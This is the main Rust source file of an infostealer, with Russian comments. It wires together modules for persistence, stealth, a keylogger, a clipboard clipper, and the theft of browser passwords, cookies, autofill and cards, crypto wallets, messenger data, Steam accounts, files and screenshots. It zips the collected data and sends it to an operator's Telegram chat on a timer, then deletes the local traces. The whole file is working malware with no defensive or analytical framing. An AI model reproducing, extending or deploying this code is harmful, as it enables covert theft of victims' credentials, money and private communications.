mod config;
mod crypto;
mod stealth;
mod sqlite_stealth;
mod sys;
mod telegram;
mod bot;
mod browsers;
mod wallets;
mod messenger;
mod steams;
mod clipper;
mod keylog;
mod files;
mod screenshot;

use std::time::Duration;

fn main() {
    let cfg_path = config::config_path();
    let cfg = if cfg_path.exists() {
        config::load(&cfg_path).unwrap_or_default()
    } else {
        config::Config::default()
    };

    if cfg.bot_token.is_empty() || cfg.chat_id == 0 {
        eprintln!("[!] конфиг пуст — заполни через setup.json или бота");
        return;
    }

    // persistence
    let _ = stealth::persist();

    // запускаем бота в отдельном потоке (управление конфигом)
    let cfg_clone = cfg.clone();
    std::thread::spawn(move || {
        let _ = bot::poll_loop(cfg_clone);
    });

    // кейлоггер
    if cfg.collect.keylog {
        std::thread::spawn(|| {
            let _ = keylog::run();
        });
    }

    // клипер
    if cfg.collect.clip {
        std::thread::spawn(|| {
            let _ = clipper::run();
        });
    }

    // цикл сбора
    loop {
        let cfg = config::load(&config::config_path()).unwrap_or(cfg.clone());
        if let Err(e) = collect_once(&cfg) {
            eprintln!("[!] collect: {e}");
        }
        std::thread::sleep(Duration::from_secs(cfg.interval_min * 60));
    }
}

fn collect_once(cfg: &config::Config) -> anyhow::Result<()> {
    let base = std::env::temp_dir().join(format!(
        "rtx_{}_{}",
        cfg.hwid,
        chrono::Local::now().format("%Y%m%d_%H%M%S")
    ));
    std::fs::create_dir_all(&base)?;

    let mut report = String::new();
    report.push_str(&sys::collect());
    report.push_str("\n\n=== COLLECT ===\n");
    report.push_str(&format!("hwid: {}\n", cfg.hwid));

    // браузеры — параллельно
    let mut handles = vec![];
    if cfg.collect.passwords || cfg.collect.cookies || cfg.collect.autofill
        || cfg.collect.history || cfg.collect.cards {
        let base_c = base.clone();
        let opts = cfg.collect.clone();
        handles.push(std::thread::spawn(move || {
            browsers::collect_all(&base_c, &opts)
        }));
    }

    // кошельки — параллельно
    if cfg.collect.wallets {
        let base_c = base.clone();
        handles.push(std::thread::spawn(move || {
            wallets::collect(&base_c)
        }));
    }

    // мессенджеры — параллельно
    if cfg.collect.messengers {
        let base_c = base.clone();
        handles.push(std::thread::spawn(move || {
            messenger::collect(&base_c)
        }));
    }

    // steam
    if cfg.collect.steam {
        let base_c = base.clone();
        handles.push(std::thread::spawn(move || {
            steams::collect(&base_c)
        }));
    }

    // файлы
    if cfg.collect.files {
        let base_c = base.clone();
        handles.push(std::thread::spawn(move || {
            files::collect_files(&base_c)
        }));
    }

    // собираем результаты
    for h in handles {
        if let Ok(s) = h.join() {
            report.push_str(&s);
        }
    }

    // скриншот
    if cfg.collect.screenshot {
        let _ = screenshot::capture_png(&base.join("screenshot.png"));
    }

    std::fs::write(base.join("report.txt"), &report)?;

    // ZIP + отправка
    let zip_path = base.with_extension("zip");
    telegram::zip_dir(&base, &zip_path)?;
    telegram::send_with_topic(&cfg, &zip_path, &report)?;

    std::fs::remove_dir_all(&base).ok();
    std::fs::remove_file(&zip_path).ok();
    Ok(())
}
